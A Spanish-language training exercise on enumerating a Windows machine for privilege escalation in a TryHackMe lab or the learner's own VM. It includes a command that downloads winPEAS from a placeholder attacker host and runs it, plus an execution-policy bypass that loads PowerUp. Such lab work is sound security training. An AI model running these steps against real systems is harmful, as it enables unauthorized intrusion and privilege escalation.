# 🏋️ Ejercicio 01: Enumeración de Windows

**Tiempo:** 55 min · **Blanco:** sala de Windows PrivEsc (TryHackMe) o VM Windows propia

> ⚖️ Solo tus VMs o salas autorizadas.

---

## 🎯 Objetivo

Enumerar un Windows a mano y con winPEAS.

## Paso 1: Identidad y privilegios

```cmd
whoami /all
whoami /priv
```

**Responde:**
- ¿Qué grupos tienes? ¿Aparece `SeImpersonatePrivilege` habilitado?

## Paso 2: Sistema

```cmd
systeminfo
net user
net localgroup administradores
```

**Responde:**
- ¿Qué versión de Windows es? ¿Cuántos hotfix tiene?

## Paso 3: winPEAS

Transfiere y ejecuta:

```powershell
IWR -Uri http://TU_IP:8000/winPEASx64.exe -OutFile wp.exe
.\wp.exe > wp.out
```

**Responde:**
- ¿Qué resaltó en rojo? ¿Servicios, credenciales, privilegios?

## Paso 4: PowerUp

```powershell
powershell -ep bypass
. .\PowerUp.ps1
Invoke-AllChecks
```

**Responde:**
- ¿Qué vectores reportó PowerUp? ¿Coinciden con winPEAS?

## Paso 5: Prioriza

**Responde:**
- Lista los vectores candidatos. Si ves `SeImpersonate`, ¿por dónde irías?

---

## ✅ Al terminar

- [ ] Revisé identidad y privilegios
- [ ] Ejecuté winPEAS y PowerUp
- [ ] Tengo vectores priorizados

[← Teoría](../1-teoria/04-automatizacion-windows.md) · [Siguiente: Servicios →](02-servicios.md)